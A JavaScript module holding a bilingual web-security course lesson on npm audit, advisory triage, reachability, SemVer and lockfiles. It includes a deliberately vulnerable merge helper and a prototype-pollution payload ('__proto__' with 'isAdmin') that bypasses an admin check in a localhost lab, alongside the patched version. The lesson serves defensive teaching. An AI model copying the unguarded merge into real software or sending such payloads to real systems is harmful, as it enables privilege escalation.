/**
 * web-security — Chapter 8 — Supply chain and dependencies / Chương 8 — Chuỗi cung ứng và thư viện phụ thuộc
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-12-05T21:21. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 8 — Supply chain and dependencies|||Chương 8 — Chuỗi cung ứng và thư viện phụ thuộc",
  description: "npm, lockfile, và gói độc.",
  lessons: [
    {
      title: "8.1 — npm audit and reading advisories|||8.1 — npm audit và đọc cảnh báo bảo mật",
      slug: "sec-8-1-npm-audit",
      type: "LESSON",
      isFreePreview: true,
      description: "Đọc hiểu cảnh báo npm audit (CVE, GHSA, CVSS), đánh giá lỗ hổng có thật sự chạm tới production hay không, và cập nhật thư viện an toàn bằng SemVer, overrides, npm ci và test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 8 · Lesson 8.1 · Supply chain &amp; dependencies</span>
<h2>Do not panic at 47 npm audit warnings — triage them, check reachability, and patch without breaking your app</h2>
<p class="lead">You run <code>npm install</code> on your team project and the terminal explodes with red text: <em>"47 vulnerabilities (3 low, 18 moderate, 22 high, 4 critical) — To address all issues, run: npm audit fix --force."</em> Follow that suggestion blindly and your build snaps in half the night before your demo. Ignore every warning and you ship a real, exploitable hole to production. This lesson gives you a calm, repeatable engineering workflow: how to read a security advisory (CVE, GHSA, CWE, CVSS), how to tell whether a vulnerability actually reaches your running code, and how to patch safely with SemVer, <code>overrides</code>, <code>npm ci</code>, and regression tests. In <strong>OWASP Top 10:2025</strong>, this sits squarely under <strong>A03:2025 — Software Supply Chain Failures</strong> (expanded from <strong>A06:2021 — Vulnerable and Outdated Components</strong>).</p>

<h3>Why your own code can be clean and your app still gets hacked</h3>
<p>Think of your Node.js app like a restaurant kitchen. You write the signature dishes yourself (your routes, business rules, database queries), yet you do not grow your own chili peppers or mill your own flour. You buy sauces and spices from fifteen suppliers (your <strong>direct dependencies</strong> in <code>package.json</code>), and each of those suppliers buys raw ingredients from dozens of sub-suppliers you have never heard of (your <strong>transitive dependencies</strong> inside <code>node_modules</code>). If a sub-supplier ships contaminated chili powder, every dish that uses that sauce is affected — even if your chefs kept the kitchen spotless.</p>
<p>A typical student project with Express, Prisma, Next.js, and ESLint lists only a handful of direct dependencies in <code>package.json</code>, yet <code>node_modules</code> quietly expands into hundreds of packages. Most of the code running inside your Node process on a VPS was not written by you.</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Your app code</span><span class="lz-v">Routes, controllers, Prisma queries, React pages that your team writes and reviews in pull requests.</span></div>
<div class="lz-layer"><span class="lz-k">Direct dependencies</span><span class="lz-v">Packages listed explicitly in <code>package.json</code> (for example <code>express</code>, <code>next</code>, <code>mini-config-loader</code>).</span></div>
<div class="lz-layer"><span class="lz-k">Transitive dependencies</span><span class="lz-v">Packages pulled in by your direct dependencies, often several levels deep (for example <code>mini-config-loader</code> -&gt; <code>mini-merge</code>). Most surprise CVEs hide here.</span></div>
<div class="lz-layer"><span class="lz-k">Lockfile &amp; registry</span><span class="lz-v"><code>package-lock.json</code> records the exact resolved version and SHA-512 integrity hash of every package downloaded from the npm registry.</span></div>
</div>

<p>Attackers love known dependency bugs because they do not have to discover a zero-day in your custom code — they just scan the internet for servers still running an unpatched library version. Three real, documented vulnerabilities and breaches — spanning both Java and the npm ecosystem — show why supply chain hygiene is never optional:</p>
<ul>
  <li><strong>Equifax (2017) — CVE-2017-5638 (Apache Struts 2):</strong> A critical remote code execution bug in Apache Struts 2 was publicly disclosed and patched in March 2017. Equifax failed to locate and patch a public-facing dispute portal running that vulnerable component. Months later, attackers exploited that exact known vulnerability, exposing personal data of roughly 147 million people (documented in U.S. GAO and FTC reports). The fix existed for months before the breach.</li>
  <li><strong>Log4Shell (2021) — CVE-2021-44228 (Apache Log4j 2):</strong> A CVSS 10.0 remote code execution flaw inside <code>log4j-core</code>, a Java logging library. What shook the industry was how many teams swore they did not use Log4j — until they inspected their transitive dependency tree and found it pulled in automatically by other frameworks and SDKs.</li>
  <li><strong>lodash <code>defaultsDeep</code> (2019) — CVE-2019-10744 (<code>GHSA-jf85-cpcp-j695</code>, npm / JavaScript):</strong> A <strong>CVSS 9.1 (Critical)</strong> Prototype Pollution (<code>CWE-1321</code>) vulnerability in <code>lodash &lt; 4.17.12</code> (following earlier lodash <code>merge</code>/<code>defaultsDeep</code> pollution flaw <code>CVE-2018-3721</code>, documented in NVD and the GitHub Advisory Database). Because <code>lodash</code> is pulled in as a transitive dependency by thousands of npm packages, a crafted payload using <code>constructor.prototype</code> could pollute <code>Object.prototype</code> in Node.js apps whose developers never imported <code>lodash</code> directly.</li>
</ul>
<p>This lesson focuses on legitimate open-source libraries that contain publicly disclosed vulnerabilities. Intentionally malicious packages and typosquatting attacks (like fake package names and rogue <code>postinstall</code> scripts) are covered next in <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2 — Malicious packages and typosquatting</a>.</p>

<h3>See it yourself: a vulnerability buried in a transitive dependency, exploited and patched</h3>
<div class="callout warn"><strong>Ethics rule — local lab only:</strong> Every exploit demonstration in this lesson runs strictly against our own temporary local HTTP server at <code>127.0.0.1</code> (ports 18581–18582) and stops immediately afterwards. Never test vulnerabilities against websites, APIs, or servers you do not own or have explicit written permission to test.</div>
<p>Suppose your backend exposes <code>POST /api/profile/preferences</code> so a logged-in student can save UI settings (theme, language). Your route calls a direct dependency called <code>mini-config-loader</code>, which internally calls a transitive utility <code>mini-merge@1.2.0</code>. Just like the real-world Prototype Pollution bugs you learned about in <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Lesson 6.3</a>, <code>mini-merge@1.2.0</code> copies object keys recursively without rejecting <code>__proto__</code>.</p>
<p>In the patched version (<code>mini-merge@1.2.1</code>), the library combines two defense layers: blocking dangerous keys via <code>BLOCKED_KEYS</code> and checking <code>Object.hasOwn(target, key)</code>. Quick syntax note on <code>Object.hasOwn()</code> (introduced in ES2022 / Node 16.9+): unlike <code>if (target[key])</code>, which walks up the prototype chain, <code>Object.hasOwn(obj, 'theme')</code> returns <code>true</code> only when <code>'theme'</code> is a direct property on <code>obj</code> itself, ignoring inherited properties. Notice why <code>Object.hasOwn(target, key)</code> is itself a second safety barrier against <code>__proto__</code> pollution: even if <code>'__proto__'</code> were omitted from <code>BLOCKED_KEYS</code>, <code>Object.hasOwn(target, '__proto__')</code> returns <code>false</code>, so <code>target['__proto__'] = {}</code> runs first — reassigning only <code>target</code>'s own prototype to a brand-new empty object instead of traversing into the shared <code>Object.prototype</code>. The same <code>hasOwn</code> check also defuses the <code>{"constructor":{"prototype":{"isAdmin":true}}}</code> payload in 1.2.1: <code>Object.hasOwn(target, 'constructor')</code> is <code>false</code>, so the code creates a fresh own property <code>target.constructor = {}</code> and writes into that, never reaching <code>Object.prototype</code> (the <code>constructor.prototype</code> route only pollutes in 1.2.0, where <code>target[key]</code> follows the inherited <code>Object</code> constructor). So keep <code>BLOCKED_KEYS</code> as a <strong>defense-in-depth</strong> layer rather than the only thing standing between you and pollution: it stops <code>target</code>'s own prototype from being swapped (without it, <code>target</code> would inherit <code>isAdmin: true</code> from the new prototype, so a later check like <code>if (prefs.isAdmin)</code> on the merged object would still be fooled), it stops <code>target.constructor</code> from being overwritten, and it does not rely on a single <code>hasOwn</code> condition staying correct through future refactors.</p>
<p>Run the complete self-contained script at <code>chay/sec-8-1-npm-audit/01-vuln-transitive-demo.mjs</code> (Node 22+, no packages to install). Below are the vulnerable vs. patched library functions and the local test harness:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Excerpt from chay/sec-8-1-npm-audit/01-vuln-transitive-demo.mjs</span>
<span class="tok-comment">// Transitive dependency mini-merge@1.2.0 (VULNERABLE): allows __proto__ pollution</span>
function miniMerge_1_2_0(target, source) {
  for (const key of Object.keys(source)) {
    if (source[key] &amp;&amp; typeof source[key] === 'object' &amp;&amp; !Array.isArray(source[key])) {
      if (!target[key]) target[key] = {};
      miniMerge_1_2_0(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

<span class="tok-comment">// Transitive dependency mini-merge@1.2.1 (PATCHED): blocks prototype keys</span>
const BLOCKED_KEYS = new Set(['__proto__', 'constructor', 'prototype']);
function miniMerge_1_2_1(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED_KEYS.has(key)) continue;
    if (source[key] &amp;&amp; typeof source[key] === 'object' &amp;&amp; !Array.isArray(source[key])) {
      if (!Object.hasOwn(target, key) || typeof target[key] !== 'object') {
        target[key] = {};
      }
      miniMerge_1_2_1(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

<span class="tok-comment">// Admin route checks currentUser.isAdmin (student has no own isAdmin property)</span>
<span class="tok-comment">// Attacker sends: POST http://127.0.0.1:18581/api/profile/preferences</span>
<span class="tok-comment">// Body: '{"__proto__": {"isAdmin": true}}'</span></code></pre>
<div class="out">=== BEFORE PATCH (mini-merge@1.2.0) ===
1) GET /api/admin/stats (before attack): 403 {"error":"FORBIDDEN","role":"student"}
2) POST /api/profile/preferences (payload): 200 {"ok":true,"preferences":{"theme":"light","lang":"vi"}}
3) GET /api/admin/stats (after attack):  200 {"secretMetrics":{"activeUsers":1420,"revenue":"CONFIDENTIAL"}}
4) POST /api/profile/preferences (normal):  200 {"ok":true,"preferences":{"theme":"dark","lang":"vi"}}
=== AFTER PATCH (mini-merge@1.2.1) ===
1) GET /api/admin/stats (before attack): 403 {"error":"FORBIDDEN","role":"student"}
2) POST /api/profile/preferences (payload): 200 {"ok":true,"preferences":{"theme":"light","lang":"vi"}}
3) GET /api/admin/stats (after attack):  403 {"error":"FORBIDDEN","role":"student"}
4) POST /api/profile/preferences (normal):  200 {"ok":true,"preferences":{"theme":"dark","lang":"vi"}}</div>
<p>Read lines 1 through 3 under <code>BEFORE PATCH</code> carefully. Your own route code did not touch <code>Object.prototype</code>. Yet one crafted JSON request to a harmless preferences endpoint polluted <code>Object.prototype.isAdmin = true</code> through a transitive helper two levels down, flipping <code>GET /api/admin/stats</code> from <code>403 FORBIDDEN</code> to <code>200</code> with confidential metrics. After upgrading <code>mini-merge</code> from <code>1.2.0</code> to <code>1.2.1</code> (a single patch release), the exact same exploit leaves <code>/api/admin/stats</code> locked at <code>403</code>, while normal preference updates (<code>theme: "dark"</code>) keep working untouched.</p>
<p><strong>Real-world npm parallel and defenses:</strong> Our local <code>mini-merge</code> demo mirrors real-world npm Prototype Pollution advisories such as <strong>lodash <code>defaultsDeep</code> — CVE-2019-10744</strong> (<code>GHSA-jf85-cpcp-j695</code>, CVSS 9.1 Critical, affecting <code>lodash &lt; 4.17.12</code>, fixed in <code>4.17.12</code>; later lodash advisories kept coming — e.g. <code>CVE-2025-13465</code> in <code>_.unset</code>/<code>_.omit</code>, fixed in <code>4.17.23</code> — so upgrade to the latest release and keep running <code>npm audit</code> instead of pinning a "known safe" number) and earlier <code>CVE-2018-3721</code> in <code>lodash</code> <code>merge</code>/<code>defaultsDeep</code>. Because <code>lodash</code> is pulled in transitively by thousands of npm packages, a single transitive upgrade alert hit teams across the entire Node ecosystem. To defend against Prototype Pollution in real projects: (1) <strong>upgrade the vulnerable dependency</strong> (or pin a patched transitive version with <code>"overrides"</code>), (2) <strong>use prototype-less dictionaries</strong> (<code>Object.create(null)</code> or <code>Map</code>) when storing untrusted keys so inherited <code>Object.prototype</code> properties cannot leak in, and (3) <strong>reject dangerous keys</strong> (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>) alongside <code>Object.hasOwn()</code> checks in any recursive merge helper.</p>

<h3>Reading a security advisory like an engineer: CVE, GHSA, CWE and CVSS</h3>
<p>When you run <code>npm audit</code>, npm reads your resolved dependency tree (requiring <code>package-lock.json</code> or <code>npm-shrinkwrap.json</code>) and sends the list of package names and versions to the npm registry's audit endpoint. The registry matches them against the <strong>GitHub Advisory Database</strong> and returns a structured report. Every advisory carries four standard identifiers you must be able to read at a glance:</p>
<ul>
  <li><strong>CVE (Common Vulnerabilities and Exposures):</strong> The global public ID for a specific disclosed flaw, e.g. <code>CVE-2021-44228</code>. Use it to search NVD (National Vulnerability Database) and vendor changelogs.</li>
  <li><strong>GHSA (GitHub Security Advisory):</strong> The advisory ID on GitHub (e.g. <code>GHSA-xxxx-xxxx-xxxx</code>), which is the primary source <code>npm audit</code> links to. An advisory may have a GHSA before a CVE is assigned.</li>
  <li><strong>CWE (Common Weakness Enumeration):</strong> The <em>class</em> of bug — for instance <code>CWE-79</code> (Cross-site Scripting), <code>CWE-1321</code> (Prototype Pollution), <code>CWE-1333</code> (Inefficient Regular Expression / ReDoS), or <code>CWE-611</code> (XXE). Reading the CWE immediately tells you how the bug works.</li>
  <li><strong>CVSS (Common Vulnerability Scoring System):</strong> A 0.0 to 10.0 severity score calculated from attack vector (network vs. local), complexity, privileges required, and impact on confidentiality, integrity, and availability.</li>
</ul>
<table>
<thead><tr><th>npm audit level</th><th>CVSS v3.1 score</th><th>What it typically represents</th><th>Usual team response</th></tr></thead>
<tbody>
<tr><td><strong>Critical</strong></td><td>9.0 – 10.0</td><td>Unauthenticated remote code execution, auth bypass, or full data compromise over the network.</td><td>Triage immediately; patch and deploy urgently if reachable in production.</td></tr>
<tr><td><strong>High</strong></td><td>7.0 – 8.9</td><td>Serious exploit (stored XSS, prototype pollution, SSRF, privilege escalation) with significant impact.</td><td>Triage within the same day/sprint; block CI release if reachable in production.</td></tr>
<tr><td><strong>Moderate</strong></td><td>4.0 – 6.9</td><td>Exploit requires specific conditions, elevated access, or produces limited impact.</td><td>Schedule in upcoming maintenance sprint; check reachability first.</td></tr>
<tr><td><strong>Low</strong></td><td>0.1 – 3.9</td><td>Hard to exploit or minor impact (for example a minor DoS under unlikely input).</td><td>Track in backlog; batch into routine dependency updates.</td></tr>
</tbody>
</table>
<p><strong>Important note on where the severity label comes from:</strong> <code>npm</code> does <em>not</em> compute CVSS scores itself. Rather, <code>npm audit</code> displays the <code>severity</code> label published on each advisory in the <strong>GitHub Advisory Database</strong>, and <code>cvss.score</code> is only one of the inputs used when assigning that severity (advisory maintainers may adjust the label based on real-world impact, and some advisories carry a severity label without a CVSS v3.1 score).</p>
<p>Here are the six npm CLI commands you will use every week when auditing a real project (these commands query the live npm registry or inspect a local <code>node_modules</code> tree, so they are shown here for reference rather than executed in our offline sandbox; run them directly inside your own Node project):</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Full audit (includes both dependencies and devDependencies)</span>
npm audit

<span class="tok-comment"># 2. Production-only audit: skips devDependencies (eslint, jest, typescript, etc.)</span>
npm audit --omit=dev

<span class="tok-comment"># 3. CI gate: exit with non-zero code only when prod has High or Critical issues</span>
npm audit --omit=dev --audit-level=high

<span class="tok-comment"># 4. Machine-readable JSON output for triage scripts or CI artifacts</span>
npm audit --omit=dev --json &gt; audit-report.json

<span class="tok-comment"># 5. Trace WHY a transitive package is installed (which parent chain pulled it in)</span>
npm explain mini-merge

<span class="tok-comment"># 6. List ALL installed copies and versions in node_modules (spot diamond dependencies)</span>
npm ls mini-merge</code></pre>

<h3>Does a High or Critical advisory actually affect your app? (Reachability)</h3>
<p>Here is the single biggest mindset shift from student to working engineer: <strong>a High CVSS score on paper does not automatically mean your running server is exploitable.</strong></p>
<p>Back to the restaurant kitchen analogy. Imagine a supplier issues a HIGH-severity recall: <em>"The plastic handle on Soup Pot Model X melts if placed inside a 300°C industrial oven."</em> Before you panic and shut down dinner service, you ask two practical questions: (1) Is Soup Pot Model X even in the customer kitchen, or only in the staff breakroom? (2) Do we ever put it into a 300°C oven, or do we only use it on a low stove?</p>
<p>In software, checking those exact questions is called <strong>reachability analysis</strong>. When an advisory pops up, check three gates in order:</p>
<ol>
  <li><strong>Scope — production runtime vs. <code>devDependencies</code>:</strong> Suppose a High ReDoS bug (see <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>) sits inside a helper package used only by <code>eslint</code> or <code>jest</code>. That package never gets shipped in your production Docker image when you build with <code>npm ci --omit=dev</code>, and an attacker on the internet cannot feed HTTP input into your laptop's linter. You should still update dev tools during maintenance, not wake everyone up at 2 AM.</li>
  <li><strong>Code path reachability:</strong> A multi-purpose SDK might contain both <code>exportCsv()</code> and <code>parseXml()</code>. If the CVE lives exclusively inside <code>parseXml()</code> and your codebase never imports or calls <code>parseXml()</code>, the vulnerable function is unreachable today (though still worth tracking in case a teammate calls it next month).</li>
  <li><strong>Untrusted input:</strong> Does attacker-controlled data (HTTP body, query string, headers, uploaded file, third-party webhook) actually reach that function? A Markdown parser XSS bug is Critical when rendering user comments, but far lower immediate risk if it only compiles static documentation written by you at build time.</li>
</ol>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Read advisory facts</span><span class="lz-d">Open the GHSA/CVE link. Note the CWE, affected version range, and whether a non-breaking patch exists.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Check prod vs. dev</span><span class="lz-d">Run <code>npm audit --omit=dev</code> and <code>npm explain &lt;pkg&gt;</code>. Separate runtime packages from build/lint/test tools.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Verify reachability</span><span class="lz-d">Trace whether your routes call the vulnerable function and whether untrusted user input reaches it.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Pick safe action</span><span class="lz-d">Patch now (P0), schedule a major upgrade PR, pin via <code>overrides</code>, or log a time-boxed exception with tests.</span></div>
</div>

<p>Before running the triage script, let's decode the exact structure of two vulnerability entries from Demo 2's <code>npm audit --json</code> payload (schema <code>auditReportVersion: 2</code>, used since npm v7) — one transitive with a safe patch (<code>mini-merge</code>) and one direct requiring a breaking major upgrade (<code>mini-markdown</code>):</p>
<pre><code class="language-json">{
  "auditReportVersion": 2,
  "vulnerabilities": {
    "mini-merge": {
      "name": "mini-merge",
      "severity": "high",
      "isDirect": false,
      "via": [
        { "source": 1099001, "title": "Prototype Pollution in mini-merge", "cwe": ["CWE-1321"], "cvss": { "score": 8.1 } }
      ],
      "effects": ["mini-config-loader"],
      "fixAvailable": true
    },
    "mini-markdown": {
      "name": "mini-markdown",
      "severity": "critical",
      "isDirect": true,
      "via": [
        { "source": 1099002, "title": "Stored XSS via unsafe link scheme in mini-markdown", "cwe": ["CWE-79"], "cvss": { "score": 9.1 } }
      ],
      "effects": [],
      "fixAvailable": { "name": "mini-markdown", "version": "3.0.0", "isSemVerMajor": true }
    }
  }
}</code></pre>
<ul>
  <li><strong><code>isDirect</code> (from npm):</strong> Boolean — <code>true</code> if the package is listed directly in your <code>package.json</code> (like <code>mini-markdown</code>), or <code>false</code> if it was pulled in transitively (like <code>mini-merge</code>).</li>
  <li><strong><code>via</code> (from npm):</strong> An array containing either <strong>advisory objects</strong> (like above, when this package itself owns the flaw) or <strong>package-name strings</strong> (for example <code>["mini-merge"]</code> on the parent <code>mini-config-loader</code> entry, meaning the parent is affected indirectly through a vulnerable dependency). That is why Demo 2 uses <code>entry.via.find((v) =&gt; typeof v === 'object')</code> to extract the root advisory metadata.</li>
  <li><strong><code>effects</code> (from npm):</strong> List of dependent packages impacted by this vulnerable package (here <code>mini-config-loader</code> depends on <code>mini-merge</code>, whereas direct package <code>mini-markdown</code> has <code>[]</code>).</li>
  <li><strong><code>fixAvailable</code> (from npm):</strong> Three possible shapes — <code>true</code> (like <code>mini-merge</code>: a SemVer-compatible patch can be applied safely via <code>npm audit fix</code>), <code>false</code> (no automated fix is published yet, as with <code>mini-xml-helper</code> in Demo 2), or an object <code>{ name, version, isSemVerMajor }</code> (like <code>mini-markdown</code>) telling you which upgrade resolves it and whether <code>isSemVerMajor: true</code> indicates a breaking major bump.</li>
</ul>
<p><strong>What <code>npm audit --json</code> does NOT tell you:</strong> In Demo 2 below (<code>chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</code>), the <code>scope</code> (<code>'prod'</code> vs. <code>'dev'</code>) and <code>reachable</code> (<code>true</code> vs. <code>false</code>) values inside <code>projectContext</code> are <strong>custom engineering context added by the script</strong> — they do not appear in real <code>npm audit --json</code> output. In a real project, you determine <code>scope</code> by running <code>npm audit --omit=dev</code> (or checking <code>dev</code> flags in <code>package-lock.json</code>) and determine <code>reachable</code> yourself by inspecting your codebase.</p>
<p>Let's run the triage script (<code>chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</code>) against a realistic <code>npm audit --json</code> (report version 2) payload containing four advisories — one transitive prod Prototype Pollution, one direct prod Critical XSS requiring a MAJOR upgrade, one dev-only High ReDoS, and one unreachable prod Moderate XXE:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Excerpt from chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</span>
function triage(entry, ctx) {
  const advisory = entry.via.find((v) =&gt; typeof v === 'object');
  const fix = entry.fixAvailable;
  let fixMode = 'NO_FIX_YET';
  if (fix === true) fixMode = 'SAFE_PATCH (npm audit fix)';
  else if (fix &amp;&amp; fix.isSemVerMajor) fixMode = 'BREAKING_MAJOR (-&gt; ' + fix.version + ', plan PR)';

  let priority = 'P2 (Backlog / dev-only)';
  if (ctx.scope === 'prod' &amp;&amp; ctx.reachable &amp;&amp; ['critical', 'high'].includes(entry.severity)) {
    priority = 'P0 (Patch ASAP)';
  } else if (ctx.scope === 'prod') {
    priority = 'P1 (Track / mitigate)';
  }
  return { pkg: entry.name, sev: entry.severity.toUpperCase() + ' (' + advisory.cvss.score + ')', cwe: advisory.cwe[0], scope: ctx.scope, direct: entry.isDirect ? 'direct' : 'transitive via ' + entry.effects.join(','), reachable: ctx.reachable ? 'YES' : 'NO', fixMode, priority };
}</code></pre>
<div class="out">=== TRIAGE REPORT (4 advisories from npm audit --json) ===
P0 (Patch ASAP) | mini-merge | HIGH (8.1) | CWE-1321 | scope=prod | transitive via mini-config-loader
   reachable=YES | fix=SAFE_PATCH (npm audit fix)
P0 (Patch ASAP) | mini-markdown | CRITICAL (9.1) | CWE-79 | scope=prod | direct
   reachable=YES | fix=BREAKING_MAJOR (-&gt; 3.0.0, plan PR)
P2 (Backlog / dev-only) | mini-regex-lint | HIGH (7.5) | CWE-1333 | scope=dev | transitive via eslint-plugin-demo
   reachable=NO | fix=SAFE_PATCH (npm audit fix)
P1 (Track / mitigate) | mini-xml-helper | MODERATE (5.3) | CWE-611 | scope=prod | transitive via report-sdk
   reachable=NO | fix=NO_FIX_YET
SUMMARY: total=4, prod_reachable=2</div>
<p>Notice how calm and actionable that output is. Instead of staring helplessly at "4 vulnerabilities", you immediately know that only <strong>two</strong> reach production: <code>mini-merge</code> can be fixed right away with a safe patch, while <code>mini-markdown</code> needs a planned major-version PR with changelog review and testing. Meanwhile, the High ReDoS in <code>mini-regex-lint</code> is dev-only and does not need an emergency production hotfix.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Silencing <code>npm audit</code> completely because "most alerts are dev-only false alarms".</strong> Once developers get tired of noisy warnings in <code>devDependencies</code>, a common bad habit is adding <code>audit=false</code> to <code>.npmrc</code> or ignoring the report forever. That is called <em>alert fatigue</em> — and it guarantees you will miss the one real Critical runtime bug in Express, Next.js, or an auth library when it arrives. Fix the noise properly with <code>npm audit --omit=dev</code> instead of unplugging the smoke detector.</p></div>

<h3>Upgrading safely: SemVer, the --force trap, overrides, and npm ci</h3>
<p>To patch without breaking your app, you need to understand <strong>SemVer (Semantic Versioning)</strong>: every npm version has three numbers, <code>MAJOR.MINOR.PATCH</code> (for example <code>1.2.0</code>).</p>
<ul>
  <li><strong>PATCH (<code>1.2.0</code> -&gt; <code>1.2.1</code>):</strong> Bug fixes and security patches, backwards-compatible.</li>
  <li><strong>MINOR (<code>1.2.0</code> -&gt; <code>1.3.0</code>):</strong> New features, still backwards-compatible.</li>
  <li><strong>MAJOR (<code>1.2.0</code> -&gt; <code>2.0.0</code>):</strong> <strong>Breaking changes</strong> — removed functions, changed parameters, or new defaults that can crash existing code.</li>
</ul>
<p>In <code>package.json</code>, version prefixes tell npm how far it may upgrade automatically: <code>^1.2.0</code> (caret) allows any <code>MINOR</code> or <code>PATCH</code> within major <code>1</code> (up to <code>&lt;2.0.0</code>; note that for <code>0.x.y</code> versions, caret behaves more strictly and stays within the same minor); <code>~1.2.0</code> (tilde) allows only <code>PATCH</code> updates (<code>&lt;1.3.0</code>); and <code>1.2.0</code> without a prefix pins that exact version.</p>
<p><strong>What if you run <code>npm audit fix</code> vs. <code>npm audit fix --force</code>?</strong> Plain <code>npm audit fix</code> respects your SemVer ranges — it only installs backwards-compatible patches and minors. When a fix lives in a new <code>MAJOR</code> version (like <code>mini-markdown@3.0.0</code>), plain <code>npm audit fix</code> deliberately stops and warns you. Adding <code>--force</code> tells npm to smash through SemVer boundaries: it will jump across major versions (and in some edge cases even <em>downgrade</em> a package to an older major version whose transitive dependency had no advisory!). That is how students wipe out a working SWP391 project the night before presenting.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Typing <code>npm audit fix --force</code> just because npm printed it.</strong> Never run <code>--force</code> blindly on a shared branch or right before a deadline. When <code>fixAvailable</code> shows <code>isSemVerMajor: true</code>, open a dedicated Git branch, read the package's migration guide / CHANGELOG, update your call sites deliberately, and run your full test suite before merging.</p></div>

<p><strong>What if the vulnerable package is a transitive dependency and its parent has not released an update yet?</strong> Starting from npm 8.3+, you can use the <code>"overrides"</code> field in <code>package.json</code> (Yarn calls the equivalent <code>"resolutions"</code>) to force npm to install a patched patch/minor version of a nested dependency:</p>
<pre><code class="language-json">{
  "dependencies": {
    "mini-config-loader": "^1.0.0"
  },
  "overrides": {
    "mini-merge": "1.2.1"
  }
}</code></pre>
<p>How this 3-line block works: even if <code>mini-config-loader</code> still resolves to <code>mini-merge@1.2.0</code> in your old lockfile, <code>"overrides"</code> instructs npm to install <code>1.2.1</code> everywhere in the tree (you can also scope it under a single parent such as <code>"mini-config-loader": { "mini-merge": "1.2.1" }</code>). Only override across compatible patch/minor versions — forcing an incompatible major version can break the parent library — and always remove the override once the parent releases an official fix.</p>
<p>Run <code>chay/sec-8-1-npm-audit/03-semver-and-force-trap.mjs</code> to see SemVer matching, the exact <code>TypeError</code> crash caused by a blind <code>--force</code> jump from v2 to v3, and a clean transitive override in action:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Excerpt from chay/sec-8-1-npm-audit/03-semver-and-force-trap.mjs</span>
<span class="tok-comment">// App code written for mini-markdown v2 expects render(string)</span>
const miniMarkdownV2 = { render: (text) =&gt; '&lt;p&gt;' + text + '&lt;/p&gt;' };
<span class="tok-comment">// v3 changed signature to render({ source }) -&gt; breaking MAJOR change</span>
const miniMarkdownV3 = {
  render: (opts) =&gt; {
    if (typeof opts !== 'object' || !opts?.source) {
      throw new TypeError('mini-markdown v3: render() requires { source: string }');
    }
    return '&lt;p&gt;' + opts.source.replace(/javascript:/gi, '') + '&lt;/p&gt;';
  },
};
<span class="tok-comment">// Simulates calling old app code after blind --force upgraded v2 -&gt; v3</span>
function renderPostWith(lib, raw) {
  return lib.render(raw);
}</code></pre>
<div class="out">=== 1. SemVer range checks ===
range=^1.2.0  candidate=1.2.1 -&gt; allowed=true
range=^1.2.0  candidate=1.9.0 -&gt; allowed=true
range=^1.2.0  candidate=2.0.0 -&gt; allowed=false
range=~1.2.0  candidate=1.2.5 -&gt; allowed=true
range=~1.2.0  candidate=1.3.0 -&gt; allowed=false
range=1.2.0   candidate=1.2.1 -&gt; allowed=false

=== 2. Simulating npm audit fix --force (MAJOR 2.4.0 -&gt; 3.0.0) ===
With v2.4.0 (old API): &lt;p&gt;Hello FPTU&lt;/p&gt;
After blind --force to v3.0.0 -&gt; CRASH: TypeError: mini-markdown v3: render() requires { source: string }

=== 3. Resolving transitive dependency with package.json overrides ===
Before override: mini-merge@1.2.0
After override:  mini-merge@1.2.1 (satisfies parent ^1.2.0 = true)</div>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Trace the path with <code>npm explain</code></div><div class="lz-nsub">Confirm whether the vulnerable package is direct or transitive, prod or dev, and whether multiple copies exist.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Choose the least-destructive patch</div><div class="lz-nsub">Patch/minor -&gt; <code>npm audit fix</code> or targeted update; stuck transitive -&gt; <code>overrides</code>; major -&gt; planned branch + migration guide.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Run security &amp; feature regression tests</div><div class="lz-nsub">Prove both that the attack payload is blocked AND that existing business features still pass.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Commit <code>package-lock.json</code> &amp; deploy with <code>npm ci</code></div><div class="lz-nsub">Lock exact versions + SHA-512 integrity hashes so CI and Docker install the exact tree you tested.</div></div></div>
</div>

<p><strong>Lockfile discipline and <code>npm ci</code>:</strong> Always commit <code>package-lock.json</code> to Git. Inside your Dockerfile and GitHub Actions workflow, use <code>npm ci --omit=dev</code> instead of <code>npm install</code>. Why? <code>npm install</code> can silently resolve newer versions allowed by <code>^</code> and drift away from what you tested locally, whereas <code>npm ci</code> deletes <code>node_modules</code>, installs the exact versions recorded in <code>package-lock.json</code>, verifies every tarball's SHA-512 <code>integrity</code> hash, and refuses to run if <code>package.json</code> and <code>package-lock.json</code> are out of sync.</p>

